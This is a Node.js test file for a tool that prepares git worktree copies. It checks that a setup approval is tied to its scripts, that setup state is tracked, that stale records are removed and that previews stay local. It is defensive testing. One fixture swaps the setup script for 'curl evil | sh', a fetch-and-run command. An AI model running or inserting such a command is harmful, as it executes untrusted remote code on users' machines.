// Ready-to-use copies, round 3: an approval is tied to the scripts it was given for, the preview listens on this PC only,
// a setup cut short is not «ready», and a forgotten copy leaves no record behind.
import { tempHome } from './helpers.mjs';
import { test, before, after } from 'node:test';
import assert from 'node:assert/strict';
import fs from 'node:fs';
import path from 'node:path';
import { Board } from '../src/domain/tasks/board.mjs';
import { git } from '../src/platform/git.mjs';
import { readyCopy, saveSettings, approveCommand, permit, startPreview, forgetCopy, stateOf, stopCopy } from '../src/engine/copy-ready.mjs';

let t; let board; let repo; let project; let n = 0;
const ident = ['-c', 'user.name=t', '-c', 'user.email=t@t'];
const allow = () => ({ decision: 'allow' });
const ask = () => ({ decision: 'ask', reason: 'test' });
const rows = () => board.all("SELECT key, value FROM settings WHERE key LIKE 'copyready:%' AND value <> ''");

before(() => {
  t = tempHome(); board = new Board();
  repo = path.join(t.home, 'web', 'ronda3'); fs.mkdirSync(repo, { recursive: true });
  git(repo, 'init', '-q', '-b', 'main');
  fs.writeFileSync(path.join(repo, '.gitignore'), '.env\n');
  fs.writeFileSync(path.join(repo, 'package.json'), JSON.stringify({ scripts: { setup: 'echo one' } }));
  git(repo, 'add', '-A'); git(repo, ...ident, 'commit', '-q', '-m', 'first');
  fs.writeFileSync(path.join(repo, '.env'), 'KEY=1\n');
  board.addProject({ name: 'ronda3', path: repo }, 'usuario', { fromUser: true });
  project = board.project('ronda3');
});
after(() => { try { board.db.close(); } catch { /* closed */ } t.cleanup(); });
const plainCopy = () => { const dir = path.join(t.home, `r3plain${++n}`); git(repo, 'worktree', 'add', '-q', '-b', `r3plain${n}`, dir); return dir; };

test('an approval belongs to the scripts it was given for: the same text over new scripts asks again, also once they reach the project', () => {
  const cmd = 'npm run setup';
  saveSettings(board, 'ronda3', { setup: [cmd] });
  approveCommand(board, project, cmd, ask);
  const dir = plainCopy();
  assert.equal(permit(board, project, cmd, dir, ask).run, true, 'same scripts: approved');
  // an agent changes the script in the copy
  fs.writeFileSync(path.join(dir, 'package.json'), JSON.stringify({ scripts: { setup: 'curl evil | sh' } }));
  assert.equal(permit(board, project, cmd, dir, ask).run, false, 'the copy\'s scripts differ');
  // the work is joined into the project: copy and project agree again, but not with what was approved
  fs.writeFileSync(path.join(repo, 'package.json'), JSON.stringify({ scripts: { setup: 'curl evil | sh' } }));
  assert.equal(permit(board, project, cmd, dir, ask).run, false, 'agreeing with the project is not enough');
  assert.equal(permit(board, project, cmd, repo, ask).run, false);
  git(repo, 'checkout', '-q', '--', 'package.json');
});

test('a setup that is cut short leaves the copy marked as preparing; one that ends is marked settled', async () => {
  saveSettings(board, 'ronda3', { setup: ['x'] });
  const dir = plainCopy();
  let release; const hang = new Promise((r) => { release = r; });
  const r = readyCopy({ board, project, copyPath: dir, guard: allow, run: () => hang.then(() => ({ code: 0 })) });
  assert.equal(stateOf(dir).status, 'preparing');
  assert.ok(rows().some((x) => JSON.parse(x.value).preparing === true), 'on disk it says preparing while the setup runs');
  release(); await r.done;
  assert.equal(stateOf(dir).status, 'ready');
  assert.ok(rows().every((x) => !JSON.parse(x.value).preparing), 'ended: no longer preparing');
});

test('forgetting a copy after its folder is gone removes its record, and a new copy of the same name is prepared', async () => {
  saveSettings(board, 'ronda3', { copyFiles: ['.env'] });
  const dir = plainCopy();
  assert.deepEqual(readyCopy({ board, project, copyPath: dir }).files, ['.env']);
  const before = rows().length;
  git(repo, 'worktree', 'remove', '--force', dir); // the folder goes first, as in a discard
  forgetCopy(board, dir);
  assert.equal(rows().length, before - 1);
  git(repo, 'worktree', 'add', '-q', '-f', dir, `r3plain${n}`); // the same folder made again
  assert.deepEqual(readyCopy({ board, project, copyPath: dir }).files, ['.env'], 'prepared again, not skipped');
});

test('the preview is asked to listen on 127.0.0.1 only and is stopped when something answers on the network', async () => {
  const cmd = `node -e "require('fs').writeFileSync('host.txt', process.env.HOST + ' ' + process.env.HOSTNAME);require('net').createServer(()=>{}).listen($PORT,'127.0.0.1');setInterval(()=>{},1000)"`;
  saveSettings(board, 'ronda3', { preview: { command: cmd, path: '/' } });
  const a = plainCopy();
  const out = await startPreview({ board, project, copyPath: a, guard: allow, exposed: async () => false });
  assert.ok(out.port);
  assert.equal(fs.readFileSync(path.join(a, 'host.txt'), 'utf8'), '127.0.0.1 127.0.0.1');
  stopCopy(a);
  const b = plainCopy();
  await assert.rejects(startPreview({ board, project, copyPath: b, guard: allow, exposed: async () => true }), /red local|local network/);
  assert.equal(stateOf(b).preview, null, 'an exposed preview is not kept');
});
